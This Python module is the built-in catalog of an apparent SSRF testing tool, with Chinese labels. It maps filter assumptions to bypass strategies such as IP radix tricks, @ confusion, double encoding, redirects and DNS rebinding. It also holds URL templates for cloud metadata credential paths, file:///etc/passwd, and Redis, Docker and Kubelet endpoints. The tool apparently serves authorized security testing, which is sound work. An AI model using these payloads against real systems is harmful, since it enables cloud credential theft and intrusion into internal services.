"""Built-in knowledge catalog: assumptions, strategies, templates and names.

All payload-like values in this module are inert strings.  Nothing here is
executed, resolved or sent anywhere.
"""

from __future__ import annotations

from dataclasses import dataclass


@dataclass(frozen=True)
class Assumption:
    id: str
    name: str
    description: str
    reason: str
    highlights: tuple[str, ...] = ()
    allowed_schemes: tuple[str, ...] = ()
    blocked_schemes: tuple[str, ...] = ()
    length_cap: int | None = None


@dataclass(frozen=True)
class Strategy:
    id: str
    name: str
    chain: tuple[str, ...]
    scenario: str
    description: str
    param_mode: bool = False
    param_name: str | None = None


@dataclass(frozen=True)
class Template:
    id: str
    name: str
    category: str
    template: str
    description: str


CATEGORY_ORDER = [
    "ip",
    "url_parse",
    "scheme",
    "encoding",
    "redirect",
    "host_dns",
    "cloud",
    "custom",
]

CATEGORY_LABELS = {
    "ip": "A · IP 表示绕过",
    "url_parse": "B · URL 解析差异",
    "scheme": "C · 协议与 Scheme",
    "encoding": "D · 编码与字符",
    "redirect": "E · 重定向与跳转",
    "host_dns": "F · 主机名与 DNS",
    "cloud": "G · 云元数据与内网服务",
    "custom": "自定义 · transforms.yaml",
}

TEMPLATE_CATEGORY_ORDER = ["probe", "param", "redirect", "headers", "services"]
TEMPLATE_CATEGORY_LABELS = {
    "probe": "基础探测",
    "param": "参数形态",
    "redirect": "重定向",
    "headers": "请求头提示",
    "services": "内网服务",
}

PROTOCOL_OPTIONS: list[tuple[str, str]] = [
    ("全部协议", "any"),
    ("仅 HTTP/HTTPS", "http_https"),
    ("Gopher", "gopher"),
    ("Dict", "dict"),
    ("File", "file"),
]

MODE_OPTIONS: list[tuple[str, str]] = [
    ("URL 变形模式", "url"),
    ("参数包装模式", "param"),
]

PARAM_NAMES: list[str] = [
    "url",
    "uri",
    "link",
    "src",
    "source",
    "target",
    "dest",
    "redirect",
    "redirect_uri",
    "next",
    "callback",
    "callback_url",
    "webhook",
    "image",
    "image_url",
    "avatar",
    "file",
    "path",
    "proxy",
    "fetch",
    "load",
    "remote",
    "host",
    "domain",
    "endpoint",
    "api",
    "feed",
    "import",
    "export",
    "preview",
    "download",
]


ASSUMPTIONS: list[Assumption] = [
    Assumption(
        id="private_ip_blocked",
        name="内网 IP 被禁止",
        description="过滤器拒绝 127.0.0.0/8、10/8、172.16/12、192.168/16、169.254/16 等内网地址。",
        reason="用整数、进制、IPv6、短地址改写主机字面量，或用 @ 混淆改变解析结果。",
        highlights=(
            "decimal_ip",
            "octal_ip",
            "hex_ip",
            "ipv6_mapped_ipv4",
            "dotted_short_ip",
            "at_userinfo",
            "at_reverse_confusion",
        ),
    ),
    Assumption(
        id="localhost_blocked",
        name="localhost 被禁止",
        description="规则显式拦截 localhost、127.0.0.1、::1 等回环名称。",
        reason="换用短地址、整数 IP、IPv6 回环、尾点或大小写变体。",
        highlights=(
            "dotted_short_ip",
            "decimal_ip",
            "ipv6_loopback",
            "localhost_trailing_dot",
            "localhost_uppercase",
        ),
    ),
    Assumption(
        id="metadata_blocked",
        name="元数据地址被禁止",
        description="过滤器拦截 169.254.169.254、metadata.google.internal 等云元数据主机。",
        reason="改写元数据 IP/DNS 主机，或借助重定向、协议相对 URL 绕过直接匹配。",
        highlights=(
            "decimal_ip",
            "hex_ip",
            "google_metadata_domain",
            "tencent_metadata_domain",
            "redirect_302_param",
            "protocol_relative",
            "dns_rebinding_placeholder",
        ),
    ),
    Assumption(
        id="scheme_whitelist_http",
        name="仅允许 http/https",
        description="URL 协议白名单只放行 http 与 https。",
        reason="使用协议相对、大小写、编码或跳转参数，避免出现被识别的协议字面量。",
        allowed_schemes=("http", "https"),
        highlights=(
            "protocol_relative",
            "mixed_case_scheme",
            "scheme_case_variant",
            "single_url_encode",
            "double_url_encode",
            "redirect_302_param",
            "open_redirect_param",
        ),
    ),
    Assumption(
        id="scheme_blacklist_gopher",
        name="gopher 被禁止",
        description="gopher:// 在协议黑名单中。",
        reason="改用 dict、file、http+unix 等替代协议，或对协议分隔符编码。",
        blocked_schemes=("gopher",),
        highlights=("scheme_dict", "scheme_file", "scheme_http_unix", "scheme_encoded_protocol"),
    ),
    Assumption(
        id="domain_whitelist",
        name="域名白名单",
        description="仅允许指定域名或后缀，其他主机被拒绝。",
        reason="利用 @ userinfo、子域名拼接、跳转或 DNS rebinding 占位绕过主机的字面量匹配。",
        highlights=(
            "at_userinfo",
            "at_reverse_confusion",
            "subdomain_splice",
            "redirect_302_param",
            "dns_rebinding_placeholder",
            "dns_rebinding_hint",
        ),
    ),
    Assumption(
        id="keyword_filter",
        name="关键字过滤（127/localhost/169.254）",
        description="规则在 URL 字符串中搜索敏感 IP 或主机关键字。",
        reason="IP 进制、短地址、IPv6 与百分号编码可改变关键字出现形式。",
        highlights=(
            "decimal_ip",
            "octal_ip",
            "hex_ip",
            "mixed_radix_ip",
            "dotted_short_ip",
            "hex_single_ip",
            "ipv6_mapped_ipv4",
            "ipv6_compatible_ipv4",
            "single_url_encode",
            "full_path_encode",
            "percent_case_mixed",
        ),
    ),
    Assumption(
        id="dot_filtered",
        name="点被过滤",
        description="过滤器移除或拒绝包含 . 的主机或载荷。",
        reason="使用整数 IP、单段十六进制等不含点的地址表示。",
        highlights=("decimal_ip", "integer_short_ip", "hex_single_ip"),
    ),
    Assumption(
        id="colon_filtered",
        name="冒号被过滤",
        description="过滤器移除或拒绝端口分隔符、IPv6 字面量中的冒号。",
        reason="省略端口、使用协议相对 URL，或编码主机部分冒号。",
        highlights=("omit_port", "protocol_relative", "scheme_encoded_protocol", "colon_encoded", "no_scheme"),
    ),
    Assumption(
        id="slash_filtered",
        name="斜杠被过滤",
        description="过滤器移除或拒绝路径或协议中的斜杠。",
        reason="编码斜杠、使用反斜杠或协议相对形式，并观察解码顺序。",
        highlights=(
            "slash_encoded",
            "single_url_encode",
            "double_url_encode",
            "percent_case_mixed",
            "backslash_confusion",
            "backslash_encoded",
            "protocol_relative",
        ),
    ),
    Assumption(
        id="at_filtered",
        name="@ 被过滤",
        description="过滤器移除或拒绝 @ 字符。",
        reason="使用 %40 编码、# 片段截断或 ? 查询混淆。",
        highlights=("at_encoded", "fragment_truncate", "query_confusion", "semicolon_path_param"),
    ),
    Assumption(
        id="hash_filtered",
        name="# 被过滤",
        description="过滤器移除或拒绝 # 字符。",
        reason="改用 ? 查询混淆或 @ userinfo 形式。",
        highlights=("query_confusion", "at_userinfo", "at_reverse_confusion"),
    ),
    Assumption(
        id="question_filtered",
        name="? 被过滤",
        description="过滤器移除或拒绝查询分隔符 ?。",
        reason="改用 # 片段截断或分号路径参数。",
        highlights=("fragment_truncate", "semicolon_path_param"),
    ),
    Assumption(
        id="backslash_filtered",
        name="反斜杠被过滤",
        description="过滤器移除或拒绝 \\ 字符。",
        reason="使用 %5c 编码，或改用 @ 用户信息混淆。",
        highlights=("backslash_encoded", "at_userinfo", "at_reverse_confusion"),
    ),
    Assumption(
        id="length_limit",
        name="长度限制",
        description="输入 URL 有较严格的长度上限（内置提示阈值为 80 字符）。",
        reason="优先使用短地址、单整数 IP、省略端口与协议相对形式。",
        length_cap=80,
        highlights=(
            "dotted_short_ip",
            "integer_short_ip",
            "hex_single_ip",
            "octal_short_ip",
            "protocol_relative",
        ),
    ),
    Assumption(
        id="single_decode_only",
        name="仅解码一次",
        description="目标只执行一次 URL 解码，或只检查一次编码层。",
        reason="使用单次编码或部分编码，让关键字在解码后仍不直接暴露在原始输入中。",
        highlights=(
            "single_url_encode",
            "partial_path_encode",
            "query_value_encoded",
            "unicode_path_encode",
            "dot_encoded_traversal",
            "slash_encoded",
        ),
    ),
    Assumption(
        id="double_decode",
        name="双重解码",
        description="目标会对参数值执行两次 URL 解码。",
        reason="使用双次编码，使第一层解码后仍保留编码形式。",
        highlights=("double_url_encode", "single_url_encode"),
    ),
    Assumption(
        id="redirect_followed",
        name="服务端跟随跳转",
        description="抓取组件会跟随 3xx Location。",
        reason="使用 302 跳转参数、跳转链、开放重定向或短链占位，把校验与最终请求分离。",
        highlights=(
            "redirect_302_param",
            "redirect_chain",
            "open_redirect_param",
            "redirect_protocol_relative",
            "redirect_callback_param",
            "short_link_placeholder",
            "dns_rebinding_hint",
        ),
    ),
    Assumption(
        id="redirect_not_followed",
        name="不跟随跳转",
        description="抓取组件不会跟随 3xx，或只检查初始 URL。",
        reason="直接使用内网地址变体，避免依赖跳转。",
        highlights=(
            "metadata_ip",
            "private_10_ip",
            "private_172_ip",
            "private_192_ip",
            "localhost_variant",
            "decimal_ip",
            "dotted_short_ip",
            "integer_short_ip",
        ),
    ),
    Assumption(
        id="dns_rebind_possible",
        name="允许 DNS rebinding",
        description="目标允许低 TTL 域名重新解析，且没有固定 IP 校验。",
        reason="使用 {rebind-domain} 占位，准备首次解析公网、二次解析内网的域名。",
        highlights=("dns_rebinding_placeholder", "dns_rebinding_hint"),
    ),
    Assumption(
        id="dns_rebind_blocked",
        name="DNS rebinding 被阻止",
        description="目标固定解析结果，或禁止再次解析到内网。",
        reason="改用 IP 进制变体与 @ 混淆，避免依赖二次解析。",
        highlights=(
            "decimal_ip",
            "hex_ip",
            "octal_ip",
            "ipv6_mapped_ipv4",
            "dotted_short_ip",
            "at_userinfo",
            "at_reverse_confusion",
        ),
    ),
    Assumption(
        id="host_header_trusted",
        name="信任 Host 头",
        description="上游按 Host 或 X-Forwarded-For 等请求头决定路由、来源或虚拟主机。",
        reason="使用 Host 头模板与 X-Forwarded-For 提示，配合主机层变体。",
        highlights=("host_header_hint", "x_forwarded_for_hint", "subdomain_splice"),
    ),
    Assumption(
        id="json_body_only",
        name="仅 JSON body 被检查",
        description="过滤器只检查 JSON body，或只有 JSON body 会进入抓取逻辑。",
        reason="在 JSON 占位中放置编码后的参数值，配合参数模式生成 JSON 形态。",
        highlights=(
            "single_url_encode",
            "double_url_encode",
            "full_path_encode",
            "percent_case_mixed",
            "unicode_path_encode",
        ),
    ),
    Assumption(
        id="form_body_only",
        name="仅表单被检查",
        description="过滤器只检查表单 body。",
        reason="在表单参数中放置编码后的值，配合参数模式生成表单形态。",
        highlights=(
            "single_url_encode",
            "double_url_encode",
            "full_path_encode",
            "percent_case_mixed",
            "partial_path_encode",
        ),
    ),
    Assumption(
        id="header_not_checked",
        name="Header 未检查",
        description="过滤器忽略请求头，而服务端或代理会读取部分头。",
        reason="使用 Host、X-Forwarded-For 或 Location 头提示配合测试。",
        highlights=("host_header_hint", "x_forwarded_for_hint", "location_header_hint"),
    ),
    Assumption(
        id="case_sensitive",
        name="大小写敏感规则",
        description="黑名单或白名单正则区分大小写。",
        reason="使用协议大小写、主机名大小写与百分号大小写混合编码。",
        highlights=(
            "mixed_case_scheme",
            "scheme_case_variant",
            "domain_case_variant",
            "percent_case_mixed",
            "localhost_uppercase",
        ),
    ),
    Assumption(
        id="regex_waf",
        name="WAF 正则匹配",
        description="WAF 用正则匹配危险字符串，解码与归一化不完整。",
        reason="叠加编码、IP 变体与 @ 混淆，降低被单条正则命中的概率。",
        highlights=(
            "single_url_encode",
            "double_url_encode",
            "percent_case_mixed",
            "full_path_encode",
            "slash_encoded",
            "decimal_ip",
            "hex_ip",
            "at_reverse_confusion",
            "fragment_truncate",
            "query_confusion",
        ),
    ),
]


STRATEGIES: list[Strategy] = [
    Strategy(
        id="internal_ip_basic",
        name="内网 IP 绕过基础",
        chain=("decimal_ip", "at_reverse_confusion"),
        scenario="简单内网 IP 黑名单；解析器按最后一个 @ 之后取主机",
        description="十进制整数 IP 去掉点分形式，再用反向 @ 混淆保留原内网主机为实际连接目标。",
    ),
    Strategy(
        id="internal_ip_enhanced",
        name="内网 IP 绕过增强",
        chain=("hex_ip", "dotted_short_ip", "single_url_encode"),
        scenario="关键字过滤与简单解码",
        description="先转十六进制 IP，再压成短地址，最后对整条 URL 做单次编码；轨迹中保留每一步中间结果。",
    ),
    Strategy(
        id="metadata_basic",
        name="元数据访问基础",
        chain=("preset_aws_imdsv1", "decimal_ip"),
        scenario="AWS IMDSv1 路径与 IP 黑名单",
        description="生成 AWS 元数据基础路径，再叠加十进制整数 IP 变体；不会请求元数据服务。",
    ),
    Strategy(
        id="metadata_enhanced",
        name="元数据访问增强",
        chain=("google_metadata_domain", "redirect_302_param", "protocol_relative"),
        scenario="元数据地址黑名单 + 服务端跟随跳转",
        description="改用 GCP 元数据域名，放入 redirect 跳转参数，再对参数中的绝对 URL 做协议相对化。",
    ),
    Strategy(
        id="domain_whitelist_bypass",
        name="域名白名单绕过",
        chain=("subdomain_splice", "at_reverse_confusion", "redirect_302_param"),
        scenario="只允许白名单域名，且存在开放重定向",
        description="拼接白名单后缀，叠加反向 @，最后包装为 redirect 参数；实际解析结果取决于目标实现。",
    ),
    Strategy(
        id="scheme_whitelist_bypass",
        name="协议白名单绕过",
        chain=("protocol_relative", "mixed_case_scheme", "partial_path_encode"),
        scenario="仅允许 http/https 的协议白名单",
        description="先转协议相对形式，再尝试协议大小写变体（无协议时该步为无操作），最后编码路径首字符。",
    ),
    Strategy(
        id="gopher_alternative",
        name="gopher 替代",
        chain=("scheme_dict", "scheme_http_unix", "scheme_encoded_protocol"),
        scenario="gopher:// 被协议黑名单拦截",
        description="改用 dict、http+unix 等替代协议，并对协议分隔符编码；均为字符串模板。",
    ),
    Strategy(
        id="double_decode",
        name="双重解码",
        chain=("single_url_encode", "double_url_encode"),
        scenario="目标对参数执行两次解码",
        description="先编码一次，再整体编码第二次，最终得到双层 URL 编码。",
    ),
    Strategy(
        id="short_length_priority",
        name="短长度优先",
        chain=("dotted_short_ip", "integer_short_ip", "omit_port"),
        scenario="输入长度受限",
        description="短地址 → 单整数 IP → 省略端口，尽量压缩长度；省略端口仅在默认端口时保持等价。",
    ),
    Strategy(
        id="no_dot_colon",
        name="无点无冒号",
        chain=("integer_short_ip", "omit_port", "scheme_encoded_protocol"),
        scenario="点与冒号都被过滤",
        description="整数 IP 去掉点，省略端口，再编码协议分隔符；最终载荷不含字面点与字面冒号（原始路径中的点需自行处理）。",
    ),
    Strategy(
        id="redirect_chain",
        name="重定向链",
        chain=("open_redirect_param", "redirect_302_param"),
        scenario="服务端跟随跳转，存在开放重定向端点",
        description="把当前内网目标放入 next 参数，再追加 redirect 参数，生成两级跳转参数链；不发送任何请求。",
    ),
    Strategy(
        id="dns_rebinding_chain",
        name="DNS rebinding 提示链",
        chain=("dns_rebinding_placeholder", "dns_rebinding_hint"),
        scenario="允许低 TTL 域名重新解析",
        description="生成 {rebind-domain} URL 占位，再包装成 ?next= 重定向占位；实际域名解析与内网目标切换需在授权环境中自行准备。",
    ),
    Strategy(
        id="host_header_bypass",
        name="Host 头绕过",
        chain=("host_header_hint", "x_forwarded_for_hint"),
        scenario="上游信任 Host / X-Forwarded-For，但过滤器不检查请求头",
        description="生成两行请求头占位文本；第一步给出 Host 头，第二步在保留前一行的情况下追加 X-Forwarded-For 提示。",
    ),
    Strategy(
        id="param_encoding_chain",
        name="参数编码链",
        chain=("single_url_encode", "double_url_encode"),
        scenario="参数值会经过一次或两次解码",
        description="预设参数名 url 并切到参数包装模式，对参数值叠加单次与双次编码，生成查询、表单与 JSON 形态。",
        param_mode=True,
        param_name="url",
    ),
    Strategy(
        id="protocol_relative_chain",
        name="协议相对链",
        chain=("protocol_relative", "mixed_case_scheme", "at_reverse_confusion"),
        scenario="协议白名单与 @ 解析差异",
        description="先转为 // 协议相对形式，再尝试协议大小写变体（无协议时该步为无操作），最后叠加反向 @ 混淆；中间结果均保留在轨迹中。",
    ),
    Strategy(
        id="cloud_metadata_multi_platform",
        name="云元数据多平台",
        chain=(
            "preset_aws_imdsv1",
            "preset_gcp_metadata",
            "preset_azure_metadata",
            "preset_aliyun_metadata",
            "preset_tencent_metadata",
        ),
        scenario="云环境探测模板",
        description="依次生成 AWS、GCP、Azure、阿里云、腾讯云模板；预览保留最后一步，变换轨迹与可移除标签可回看任一平台。",
    ),
]


TEMPLATES: list[Template] = [
    # Basic probes
    Template("http_host_port", "HTTP 主机端口", "probe", "http://{HOST}:{PORT}/", "基础 HTTP 目标骨架"),
    Template("loopback_port", "回环端口", "probe", "http://127.0.0.1:{PORT}/", "本机服务端口骨架"),
    Template("localhost_port", "localhost 端口", "probe", "http://localhost:{PORT}/", "localhost 目标骨架"),
    Template("ipv6_loopback_port", "IPv6 回环端口", "probe", "http://[::1]:{PORT}/", "IPv6 回环目标骨架"),
    Template("aws_metadata", "AWS 元数据基础", "probe", "http://169.254.169.254/latest/meta-data/", "AWS IMDSv1 基础路径"),
    Template("gcp_metadata", "GCP 元数据基础", "probe", "http://metadata.google.internal/computeMetadata/v1/", "GCP 元数据基础路径"),
    Template("aliyun_metadata", "阿里云元数据基础", "probe", "http://100.100.100.200/latest/meta-data/", "阿里云 ECS 元数据基础路径"),
    Template("tencent_metadata", "腾讯云元数据基础", "probe", "http://metadata.tencentyun.com/latest/meta-data/", "腾讯云 CVM 元数据基础路径"),
    Template("docker_containers", "Docker 容器列表", "probe", "http://127.0.0.1:2375/containers/json", "未加密 Docker API 路径骨架"),
    Template("redis_gopher", "Redis gopher 基础", "probe", "gopher://127.0.0.1:6379/_INFO", "仅 INFO 命令骨架，不含写文件 payload"),
    Template("dict_redis", "dict 协议基础", "probe", "dict://127.0.0.1:6379/info", "dict 协议基础骨架"),
    Template("file_passwd", "file 协议基础", "probe", "file:///etc/passwd", "本地文件路径占位，不读取文件"),
    Template("http_unix_docker", "http+unix Docker", "probe", "http+unix://%2Fvar%2Frun%2Fdocker.sock/containers/json", "Unix Socket 路径骨架"),
    Template("aws_iam", "AWS 角色凭据路径", "probe", "http://169.254.169.254/latest/meta-data/iam/security-credentials/", "仅路径占位，不枚举角色"),
    Template("metadata_path", "元数据路径参数", "probe", "http://169.254.169.254/latest/meta-data/{PATH}", "追加元数据子路径占位"),
    Template("host_path", "HTTP 主机路径", "probe", "http://{HOST}:{PORT}/{PATH}", "主机、端口、路径占位骨架"),
    # Parameter shapes
    Template("param_http", "查询参数 http 值", "param", "?{PARAM}=http://{HOST}:{PORT}/", "原始 query 参数值"),
    Template("param_relative", "查询参数协议相对值", "param", "?{PARAM}=//{HOST}:{PORT}/", "协议相对 query 参数值"),
    Template("param_encoded", "查询参数单次编码", "param", "?{PARAM}=http%3A%2F%2F{HOST}%3A{PORT}%2F", "参数值单次编码"),
    Template("param_double_encoded", "查询参数双次编码", "param", "?{PARAM}=http%253A%252F%252F{HOST}%253A{PORT}%252F", "参数值双次编码"),
    Template("param_amp", "追加参数形态", "param", "&{PARAM}=http://{HOST}:{PORT}/", "已有查询串时的追加形态"),
    Template("param_json", "JSON body 占位", "param", '{"{PARAM}":"http://{HOST}:{PORT}/"}', "JSON 请求体占位"),
    Template("param_form", "表单 body 占位", "param", "{PARAM}=http://{HOST}:{PORT}/", "application/x-www-form-urlencoded 占位"),
    Template("param_header", "Header 占位", "param", "X-Forwarded-For: {HOST}", "请求头形态占位"),
    Template("param_array", "数组参数形态", "param", "?{PARAM}[]=http://{HOST}:{PORT}/", "PHP/框架数组参数占位"),
    Template("param_object", "对象参数形态", "param", "?{PARAM}[0]=http://{HOST}:{PORT}/", "索引对象参数占位"),
    # Redirects
    Template("redirect", "redirect 参数", "redirect", "?redirect=http://{HOST}:{PORT}/", "redirect 跳转参数"),
    Template("redirect_next", "next 协议相对参数", "redirect", "?next=//{HOST}:{PORT}/", "next 协议相对跳转参数"),
    Template("redirect_callback", "url + callback 参数", "redirect", "?url=http://{HOST}:{PORT}/&callback={CALLBACK}", "URL 与回调参数组合占位"),
    Template("open_redirect", "开放重定向组合", "redirect", "{TARGET}?next=http://{HOST}:{PORT}/", "在目标端点后追加 next 参数"),
    Template("redirect_chain", "两级跳转参数", "redirect", "?next=http://{HOST}:{PORT}/&redirect={CALLBACK}", "next 与 redirect 两级占位"),
    # Header hints
    Template("aws_token_header", "AWS IMDSv2 Token 头", "headers", "X-aws-ec2-metadata-token: {TOKEN}", "仅请求头提示，不获取令牌"),
    Template("gcp_header", "GCP Metadata-Flavor", "headers", "Metadata-Flavor: Google", "GCP 元数据请求头提示"),
    Template("azure_header", "Azure Metadata 头", "headers", "Metadata: true", "Azure 实例元数据请求头提示"),
    Template("aliyun_xff_header", "阿里云 X-Forwarded-For", "headers", "X-Forwarded-For: 127.0.0.1", "阿里云元数据常见请求头提示"),
    Template("host_header", "Host 头占位", "headers", "Host: {HOST}:{PORT}", "虚拟主机 Host 头占位"),
    # Internal services
    Template("service_redis_ping", "Redis PING", "services", "gopher://127.0.0.1:6379/_PING", "Redis gopher PING 骨架"),
    Template("service_mysql", "MySQL gopher 占位", "services", "gopher://127.0.0.1:3306/_...", "仅端口与协议占位"),
    Template("service_fastcgi", "FastCGI gopher 占位", "services", "gopher://127.0.0.1:9000/_...", "仅端口与协议占位"),
    Template("service_elasticsearch", "Elasticsearch 索引列表", "services", "http://127.0.0.1:9200/_cat/indices", "索引列表路径骨架"),
    Template("service_docker_version", "Docker 版本接口", "services", "http://127.0.0.1:2375/version", "Docker Engine 版本路径"),
    Template("service_kubernetes", "Kubelet pods", "services", "http://127.0.0.1:10250/pods", "Kubelet pods 路径骨架"),
    Template("service_consul", "Consul Agent 信息", "services", "http://127.0.0.1:8500/v1/agent/self", "Consul agent 自检路径"),
    Template("service_etcd", "etcd 版本接口", "services", "http://127.0.0.1:2379/version", "etcd 版本路径"),
]
